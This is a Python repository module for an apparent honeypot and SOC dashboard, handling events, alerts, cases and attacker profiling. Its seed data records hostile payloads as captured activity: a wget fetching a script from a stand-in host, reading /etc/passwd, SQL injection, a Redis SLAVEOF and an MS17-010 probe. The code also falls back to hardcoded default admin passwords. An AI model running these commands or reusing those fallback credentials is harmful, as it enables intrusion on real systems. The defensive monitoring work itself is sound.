"""Dual-mode persistence repository: PostgreSQL (prod) or SQLite WAL (local)."""

from __future__ import annotations

import hashlib
import json
import os
import sqlite3
import threading
import uuid
from collections import Counter
from datetime import datetime, timedelta, timezone
from itertools import combinations
from pathlib import Path
from typing import Any

from auth import hash_password


def utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds")


KNOWN_IP_GEO: dict[str, dict[str, Any]] = {
    "198.51.100.14": {"country": "Russia", "city": "Moscow", "lat": 55.75, "lon": 37.62},
    "203.0.113.42": {"country": "China", "city": "Beijing", "lat": 39.90, "lon": 116.40},
    "192.0.2.77": {"country": "United States", "city": "Ashburn", "lat": 39.04, "lon": -77.49},
    "198.51.100.88": {"country": "Netherlands", "city": "Amsterdam", "lat": 52.37, "lon": 4.90},
    "198.51.100.99": {"country": "Germany", "city": "Frankfurt", "lat": 50.11, "lon": 8.68},
    "203.0.113.105": {"country": "Brazil", "city": "Sao Paulo", "lat": -23.55, "lon": -46.63},
    "203.0.113.230": {"country": "Romania", "city": "Bucharest", "lat": 44.43, "lon": 26.10},
}


def resolve_geo(ip: str) -> dict[str, Any]:
    if ip in KNOWN_IP_GEO:
        return dict(KNOWN_IP_GEO[ip])
    if ip.startswith(("127.", "10.", "192.168.", "172.16.")) or ip == "::1":
        return {"country": "Local Lab", "city": "Loopback", "lat": 20.59, "lon": 78.96}
    digest = hashlib.sha256(ip.encode("utf-8")).digest()
    regions = [
        {"country": "United Kingdom", "city": "London", "lat": 51.51, "lon": -0.13},
        {"country": "Singapore", "city": "Singapore", "lat": 1.35, "lon": 103.82},
        {"country": "Japan", "city": "Tokyo", "lat": 35.68, "lon": 139.69},
        {"country": "Ukraine", "city": "Kyiv", "lat": 50.45, "lon": 30.52},
    ]
    return dict(regions[digest[0] % len(regions)])


class Repository:
    """Unified DB layer supporting PostgreSQL (psycopg) and SQLite WAL seamlessly."""

    def __init__(self, database_url: str) -> None:
        self.database_url = database_url
        self._lock = threading.RLock()
        self.is_postgres = database_url.startswith(("postgres://", "postgresql://"))
        self.backend = "postgresql" if self.is_postgres else "sqlite_wal"
        self._ph = "%s" if self.is_postgres else "?"

        if self.is_postgres:
            import psycopg
            from psycopg.rows import dict_row

            self._conn = psycopg.connect(database_url, autocommit=True, row_factory=dict_row)
        else:
            raw_path = database_url.replace("sqlite:///", "", 1)
            db_path = Path(raw_path)
            db_path.parent.mkdir(parents=True, exist_ok=True)
            self._conn = sqlite3.connect(str(db_path), check_same_thread=False)
            self._conn.row_factory = sqlite3.Row
            self._conn.execute("PRAGMA journal_mode=WAL;")
            self._conn.execute("PRAGMA synchronous=NORMAL;")

        self._init_schema()
        self._ensure_default_users()

    def _exec(self, sql: str, params: tuple[Any, ...] = ()) -> Any:
        q = sql.replace("?", self._ph) if self.is_postgres else sql
        cur = self._conn.cursor()
        cur.execute(q, params)
        return cur

    def _fetchall(self, sql: str, params: tuple[Any, ...] = ()) -> list[dict[str, Any]]:
        with self._lock:
            rows = self._exec(sql, params).fetchall()
            return [dict(r) for r in rows]

    def _fetchone(self, sql: str, params: tuple[Any, ...] = ()) -> dict[str, Any] | None:
        with self._lock:
            row = self._exec(sql, params).fetchone()
            return dict(row) if row else None

    def _init_schema(self) -> None:
        id_col = "SERIAL PRIMARY KEY" if self.is_postgres else "INTEGER PRIMARY KEY AUTOINCREMENT"
        statements = [
            f"""CREATE TABLE IF NOT EXISTS users (
                id {id_col},
                email TEXT UNIQUE NOT NULL,
                name TEXT NOT NULL,
                role TEXT NOT NULL,
                password_hash TEXT NOT NULL,
                created_at TEXT NOT NULL
            )""",
            f"""CREATE TABLE IF NOT EXISTS events (
                id {id_col},
                event_id TEXT UNIQUE NOT NULL,
                timestamp TEXT NOT NULL,
                source TEXT NOT NULL,
                sensor_id TEXT NOT NULL,
                session_id TEXT NOT NULL,
                service TEXT NOT NULL,
                action TEXT NOT NULL,
                src_ip TEXT NOT NULL,
                src_port INTEGER DEFAULT 0,
                dst_port INTEGER DEFAULT 0,
                username TEXT DEFAULT '',
                password TEXT DEFAULT '',
                payload TEXT DEFAULT '',
                metadata_json TEXT DEFAULT '{{}}',
                mitre_json TEXT DEFAULT '[]',
                matched_rules_json TEXT DEFAULT '[]',
                kill_chain_stage TEXT DEFAULT 'Reconnaissance',
                severity TEXT DEFAULT 'low',
                tool_signature TEXT DEFAULT '',
                country TEXT DEFAULT '',
                city TEXT DEFAULT '',
                lat REAL DEFAULT 0.0,
                lon REAL DEFAULT 0.0
            )""",
            f"""CREATE TABLE IF NOT EXISTS alerts (
                id {id_col},
                alert_id TEXT UNIQUE NOT NULL,
                timestamp TEXT NOT NULL,
                source TEXT NOT NULL,
                service TEXT NOT NULL,
                src_ip TEXT NOT NULL,
                severity TEXT NOT NULL,
                mitre_json TEXT DEFAULT '[]',
                summary TEXT NOT NULL,
                acknowledged INTEGER DEFAULT 0
            )""",
            f"""CREATE TABLE IF NOT EXISTS cases (
                id {id_col},
                case_id TEXT UNIQUE NOT NULL,
                title TEXT NOT NULL,
                src_ip TEXT NOT NULL,
                severity TEXT NOT NULL,
                status TEXT NOT NULL,
                source TEXT NOT NULL,
                summary TEXT DEFAULT '',
                created_by TEXT NOT NULL,
                created_at TEXT NOT NULL,
                updated_at TEXT NOT NULL
            )""",
            f"""CREATE TABLE IF NOT EXISTS case_notes (
                id {id_col},
                case_id TEXT NOT NULL,
                author TEXT NOT NULL,
                note TEXT NOT NULL,
                created_at TEXT NOT NULL
            )""",
            f"""CREATE TABLE IF NOT EXISTS artifacts (
                id {id_col},
                timestamp TEXT NOT NULL,
                source TEXT NOT NULL,
                session_id TEXT NOT NULL,
                src_ip TEXT NOT NULL,
                service TEXT NOT NULL,
                filename TEXT NOT NULL,
                sha256 TEXT NOT NULL,
                size_bytes INTEGER DEFAULT 0,
                preview_strings TEXT DEFAULT ''
            )""",
        ]
        with self._lock:
            for stmt in statements:
                self._exec(stmt)
            if not self.is_postgres:
                self._conn.commit()

    def _ensure_default_users(self) -> None:
        defaults = [
            ("admin@sentinelnet.local", "SOC Admin", "admin", os.getenv("ADMIN_PASSWORD", "Admin@123!")),
            ("analyst@sentinelnet.local", "SOC Analyst", "analyst", os.getenv("ANALYST_PASSWORD", "Analyst@123!")),
            ("viewer@sentinelnet.local", "Audit Viewer", "viewer", os.getenv("VIEWER_PASSWORD", "Viewer@123!")),
        ]
        for email, name, role, pwd in defaults:
            if not self.get_user_by_email(email):
                with self._lock:
                    self._exec(
                        "INSERT INTO users (email, name, role, password_hash, created_at) VALUES (?, ?, ?, ?, ?)",
                        (email, name, role, hash_password(pwd), utc_now_iso()),
                    )
                    if not self.is_postgres:
                        self._conn.commit()

    # ---------- Users ----------
    def get_user_by_email(self, email: str) -> dict[str, Any] | None:
        return self._fetchone("SELECT * FROM users WHERE LOWER(email) = LOWER(?)", (email,))

    # ---------- Events ----------
    def insert_event(self, ev: dict[str, Any]) -> None:
        with self._lock:
            self._exec(
                """INSERT INTO events (
                    event_id, timestamp, source, sensor_id, session_id, service, action,
                    src_ip, src_port, dst_port, username, password, payload, metadata_json,
                    mitre_json, matched_rules_json, kill_chain_stage, severity, tool_signature,
                    country, city, lat, lon
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                (
                    ev["event_id"], ev["timestamp"], ev["source"], ev["sensor_id"], ev["session_id"],
                    ev["service"], ev["action"], ev["src_ip"], ev["src_port"], ev["dst_port"],
                    ev["username"], ev["password"], ev["payload"], json.dumps(ev["metadata"]),
                    json.dumps(ev["mitre_techniques"]), json.dumps(ev["matched_rules"]),
                    ev["kill_chain_stage"], ev["severity"], ev["tool_signature"],
                    ev["country"], ev["city"], ev["lat"], ev["lon"],
                ),
            )
            if ev["metadata"].get("sha256"):
                self._exec(
                    """INSERT INTO artifacts (
                        timestamp, source, session_id, src_ip, service, filename, sha256, size_bytes, preview_strings
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                    (
                        ev["timestamp"], ev["source"], ev["session_id"], ev["src_ip"], ev["service"],
                        str(ev["metadata"].get("filename", "sample.bin")),
                        str(ev["metadata"]["sha256"]),
                        int(ev["metadata"].get("size_bytes", 0)),
                        str(ev["metadata"].get("preview_strings", ""))[:400],
                    ),
                )
            if not self.is_postgres:
                self._conn.commit()

    @staticmethod
    def _decode_event(row: dict[str, Any]) -> dict[str, Any]:
        return {
            **{k: v for k, v in row.items() if k not in ("metadata_json", "mitre_json", "matched_rules_json")},
            "metadata": json.loads(row.get("metadata_json") or "{}"),
            "mitre_techniques": json.loads(row.get("mitre_json") or "[]"),
            "matched_rules": json.loads(row.get("matched_rules_json") or "[]"),
        }

    def query_events(
        self,
        *,
        limit: int = 150,
        source: str | None = None,
        service: str | None = None,
        severity: str | None = None,
        session_id: str | None = None,
        search: str | None = None,
        ascending: bool = False,
    ) -> list[dict[str, Any]]:
        clauses: list[str] = []
        params: list[Any] = []
        if source and source != "all":
            clauses.append("source = ?")
            params.append(source)
        if service:
            clauses.append("service = ?")
            params.append(service.lower())
        if severity:
            clauses.append("severity = ?")
            params.append(severity.lower())
        if session_id:
            clauses.append("session_id = ?")
            params.append(session_id)
        if search:
            like = f"%{search}%"
            clauses.append("(payload LIKE ? OR src_ip LIKE ? OR username LIKE ? OR mitre_json LIKE ? OR tool_signature LIKE ?)")
            params.extend([like, like, like, like, like])
        where = f"WHERE {' AND '.join(clauses)}" if clauses else ""
        order = "ASC" if ascending else "DESC"
        params.append(max(1, min(limit, 2000)))
        rows = self._fetchall(f"SELECT * FROM events {where} ORDER BY timestamp {order}, id {order} LIMIT ?", tuple(params))
        return [self._decode_event(r) for r in rows]

    def get_artifacts(self, source: str | None = None, limit: int = 100) -> list[dict[str, Any]]:
        if source and source != "all":
            return self._fetchall("SELECT * FROM artifacts WHERE source = ? ORDER BY id DESC LIMIT ?", (source, limit))
        return self._fetchall("SELECT * FROM artifacts ORDER BY id DESC LIMIT ?", (limit,))

    # ---------- Alerts ----------
    def insert_alert(self, ev: dict[str, Any]) -> dict[str, Any]:
        alert = {
            "alert_id": f"ALR-{uuid.uuid4().hex[:8].upper()}",
            "timestamp": ev["timestamp"],
            "source": ev["source"],
            "service": ev["service"],
            "src_ip": ev["src_ip"],
            "severity": ev["severity"],
            "mitre_techniques": ev["mitre_techniques"],
            "summary": f"{ev['service'].upper()} {ev['action']} from {ev['src_ip']}: {ev['payload'][:120]}",
            "acknowledged": 0,
        }
        with self._lock:
            self._exec(
                """INSERT INTO alerts (alert_id, timestamp, source, service, src_ip, severity, mitre_json, summary, acknowledged)
                   VALUES (?, ?, ?, ?, ?, ?, ?, ?, 0)""",
                (
                    alert["alert_id"], alert["timestamp"], alert["source"], alert["service"],
                    alert["src_ip"], alert["severity"], json.dumps(alert["mitre_techniques"]), alert["summary"],
                ),
            )
            if not self.is_postgres:
                self._conn.commit()
        return alert

    def list_alerts(self, source: str | None = None, limit: int = 80) -> list[dict[str, Any]]:
        if source and source != "all":
            rows = self._fetchall("SELECT * FROM alerts WHERE source = ? ORDER BY id DESC LIMIT ?", (source, limit))
        else:
            rows = self._fetchall("SELECT * FROM alerts ORDER BY id DESC LIMIT ?", (limit,))
        for r in rows:
            r["mitre_techniques"] = json.loads(r.pop("mitre_json", "[]") or "[]")
            r["acknowledged"] = bool(r["acknowledged"])
        return rows

    def ack_alert(self, alert_id: str) -> bool:
        with self._lock:
            cur = self._exec("UPDATE alerts SET acknowledged = 1 WHERE alert_id = ?", (alert_id,))
            if not self.is_postgres:
                self._conn.commit()
            return cur.rowcount > 0

    # ---------- Cases ----------
    def create_case(self, title: str, src_ip: str, severity: str, source: str, summary: str, author: str) -> dict[str, Any]:
        now = utc_now_iso()
        case_id = f"CASE-{uuid.uuid4().hex[:6].upper()}"
        with self._lock:
            self._exec(
                """INSERT INTO cases (case_id, title, src_ip, severity, status, source, summary, created_by, created_at, updated_at)
                   VALUES (?, ?, ?, ?, 'open', ?, ?, ?, ?, ?)""",
                (case_id, title, src_ip, severity, source, summary, author, now, now),
            )
            if not self.is_postgres:
                self._conn.commit()
        return self.get_case(case_id) or {}

    def list_cases(self) -> list[dict[str, Any]]:
        cases = self._fetchall("SELECT * FROM cases ORDER BY id DESC LIMIT 100")
        for c in cases:
            c["notes"] = self._fetchall("SELECT author, note, created_at FROM case_notes WHERE case_id = ? ORDER BY id ASC", (c["case_id"],))
        return cases

    def get_case(self, case_id: str) -> dict[str, Any] | None:
        c = self._fetchone("SELECT * FROM cases WHERE case_id = ?", (case_id,))
        if not c:
            return None
        c["notes"] = self._fetchall("SELECT author, note, created_at FROM case_notes WHERE case_id = ? ORDER BY id ASC", (case_id,))
        return c

    def update_case(self, case_id: str, status: str | None, severity: str | None, note: str | None, author: str) -> dict[str, Any] | None:
        existing = self.get_case(case_id)
        if not existing:
            return None
        now = utc_now_iso()
        with self._lock:
            self._exec(
                "UPDATE cases SET status = ?, severity = ?, updated_at = ? WHERE case_id = ?",
                (status or existing["status"], severity or existing["severity"], now, case_id),
            )
            if note:
                self._exec(
                    "INSERT INTO case_notes (case_id, author, note, created_at) VALUES (?, ?, ?, ?)",
                    (case_id, author, note, now),
                )
            if not self.is_postgres:
                self._conn.commit()
        return self.get_case(case_id)

    # ---------- Analytics ----------
    def get_overview(self, source: str | None, tech_meta: dict[str, dict[str, str]]) -> dict[str, Any]:
        events = self.query_events(limit=2000, source=source, ascending=True)
        svc_counts: Counter[str] = Counter()
        sev_counts: Counter[str] = Counter()
        src_counts: Counter[str] = Counter()
        tech_counts: Counter[str] = Counter()
        tactic_counts: Counter[str] = Counter()
        pwd_counts: Counter[str] = Counter()
        sessions: dict[str, set[str]] = {}
        ips: dict[str, list[dict[str, Any]]] = {}

        for e in events:
            svc_counts[e["service"]] += 1
            sev_counts[e["severity"]] += 1
            src_counts[e["source"]] += 1
            if e["password"]:
                pwd_counts[e["password"]] += 1
            ips.setdefault(e["src_ip"], []).append(e)
            for t in e["mitre_techniques"]:
                tech_counts[t] += 1
                tactic_counts[tech_meta.get(t, {}).get("tactic", "Other")] += 1
                sessions.setdefault(e["session_id"], set()).add(t)

        pairs: Counter[tuple[str, str]] = Counter()
        for ts in sessions.values():
            for a, b in combinations(sorted(ts), 2):
                pairs[(a, b)] += 1

        profiles = []
        for ip, evs in ips.items():
            svcs = sorted({x["service"] for x in evs})
            techs = sorted({t for x in evs for t in x["mitre_techniques"]})
            tools = sorted({x["tool_signature"] for x in evs if x["tool_signature"]})
            score = min(100, len(evs) * 2 + len(svcs) * 8 + len(techs) * 4 + (15 if any(x["severity"] == "critical" for x in evs) else 0))
            cls = "APT / Advanced" if len(svcs) >= 3 and len(techs) >= 5 else ("Targeted / Manual" if len(techs) >= 3 else "Automated Scanner")
            last = evs[-1]
            profiles.append({
                "src_ip": ip, "country": last["country"], "city": last["city"],
                "lat": last["lat"], "lon": last["lon"], "event_count": len(evs),
                "services": svcs, "techniques": techs, "tools": tools,
                "risk_score": score, "classification": cls,
                "kill_chain_stage": last["kill_chain_stage"],
                "sources": sorted({x["source"] for x in evs}),
            })
        profiles.sort(key=lambda p: (p["risk_score"], p["event_count"]), reverse=True)

        alerts = self.list_alerts(source=source, limit=100)
        unacked = sum(1 for a in alerts if not a["acknowledged"])

        return {
            "source_filter": source or "all",
            "totals": {
                "events": len(events),
                "unique_ips": len(profiles),
                "sessions": len({e["session_id"] for e in events if e["session_id"]}),
                "open_alerts": unacked,
                "open_cases": sum(1 for c in self.list_cases() if c["status"] in ("open", "investigating")),
                "critical_high": sev_counts["critical"] + sev_counts["high"],
                "live_events": src_counts["live_sensor"],
                "lab_events": src_counts["lab_simulation"],
            },
            "services": [{"service": k, "count": v} for k, v in svc_counts.most_common()],
            "severities": {k: sev_counts[k] for k in ("critical", "high", "medium", "low")},
            "passwords": [{"word": k, "count": v} for k, v in pwd_counts.most_common(18)],
            "profiles": profiles,
            "mitre": {
                "heatmap": [
                    {"id": tid, "count": c, **tech_meta.get(tid, {"name": tid, "tactic": "Other", "severity": "low"})}
                    for tid, c in tech_counts.most_common()
                ],
                "tactics": [{"tactic": k, "count": v} for k, v in tactic_counts.most_common()],
                "chains": [{"source": a, "target": b, "count": c} for (a, b), c in pairs.most_common(10)],
            },
        }

    def get_sessions(self, source: str | None = None, service: str | None = None, limit: int = 40) -> list[dict[str, Any]]:
        events = self.query_events(limit=2000, source=source, service=service, ascending=True)
        grouped: dict[str, list[dict[str, Any]]] = {}
        for e in events:
            grouped.setdefault(e["session_id"] or f"{e['service']}-{e['src_ip']}", []).append(e)
        out = []
        for sid, evs in grouped.items():
            last = evs[-1]
            out.append({
                "session_id": sid, "service": last["service"], "source": last["source"],
                "src_ip": last["src_ip"], "country": last["country"],
                "event_count": len(evs),
                "command_count": sum(1 for x in evs if x["action"] in ("command", "lateral_movement")),
                "kill_chain_stage": last["kill_chain_stage"],
                "end_time": last["timestamp"],
            })
        out.sort(key=lambda s: s["end_time"], reverse=True)
        return out[:limit]

    def close(self) -> None:
        with self._lock:
            self._conn.close()


def seed_initial_events(ingest_fn: Any) -> int:
    """Seed clearly tagged live_sensor baseline + lab_simulation examples so UI opens populated."""
    now = datetime.now(timezone.utc)

    def ts(mins_ago: float) -> str:
        return (now - timedelta(minutes=mins_ago)).isoformat(timespec="milliseconds")

    samples = [
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "auth_attempt", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "password": "Password123!", "payload": "SSH login attempt user=root", "timestamp": ts(92)},
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "auth_success", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "password": "Password123!", "payload": "Decoy shell opened for root", "timestamp": ts(91.8)},
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "command", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "payload": "uname -a", "metadata": {"response": "Linux srv-dmz-01 5.15.0-91-generic x86_64"}, "timestamp": ts(91.5)},
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "command", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "payload": "cat /etc/passwd", "metadata": {"response": "root:x:0:0:root:/root:/bin/bash\nadmin:x:1000:1000::/home/admin:/bin/bash"}, "timestamp": ts(91.2)},
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "command", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "payload": "wget http://cdn-drop-check.xyz/agent.sh", "metadata": {"response": "[SIMULATED] Blocked outbound request."}, "timestamp": ts(90.9)},
        {"source": "live_sensor", "sensor_id": "edge-ssh-01", "service": "ssh", "action": "lateral_movement", "src_ip": "198.51.100.14", "session_id": "edge-ssh-a1", "username": "root", "payload": "ssh admin@10.20.1.44", "metadata": {"response": "ssh: connect timed out"}, "timestamp": ts(90.4)},
        {"source": "live_sensor", "sensor_id": "edge-http-01", "service": "http", "action": "http_request", "src_ip": "192.0.2.77", "session_id": "edge-http-b2", "payload": "GET /wp-login.php", "metadata": {"user_agent": "Nikto/2.5.0"}, "timestamp": ts(74)},
        {"source": "live_sensor", "sensor_id": "edge-http-01", "service": "http", "action": "http_request", "src_ip": "192.0.2.77", "session_id": "edge-http-b2", "payload": "GET /api/v1/users?id=1' OR '1'='1", "metadata": {"user_agent": "sqlmap/1.7.11"}, "timestamp": ts(73)},
        {"source": "live_sensor", "sensor_id": "edge-redis-01", "service": "redis", "action": "exploit_probe", "src_ip": "203.0.113.105", "session_id": "edge-redis-c3", "payload": "SLAVEOF pool-node.xyz 6379", "metadata": {"cryptominer_indicator": True}, "timestamp": ts(52)},
        {"source": "live_sensor", "sensor_id": "edge-smb-01", "service": "smb", "action": "exploit_probe", "src_ip": "203.0.113.42", "session_id": "edge-smb-d4", "payload": "TREE_CONNECT \\\\target\\IPC$ MS17-010 Trans2", "metadata": {"share_enum": True}, "timestamp": ts(38)},
        {"source": "live_sensor", "sensor_id": "edge-ftp-01", "service": "ftp", "action": "file_upload", "src_ip": "203.0.113.230", "session_id": "edge-ftp-e5", "username": "anonymous", "payload": "STOR bot_drop.bin", "metadata": {"filename": "bot_drop.bin", "sha256": hashlib.sha256(b"DEMO_SAMPLE_META").hexdigest(), "size_bytes": 16, "preview_strings": "DEMO_SAMPLE_META"}, "timestamp": ts(29)},
        {"source": "live_sensor", "sensor_id": "edge-mysql-01", "service": "mysql", "action": "query", "src_ip": "198.51.100.14", "session_id": "edge-mysql-f6", "username": "root", "payload": "SELECT user, host FROM mysql.user;", "timestamp": ts(22)},
    ]
    for s in samples:
        ingest_fn(s)
    return len(samples)
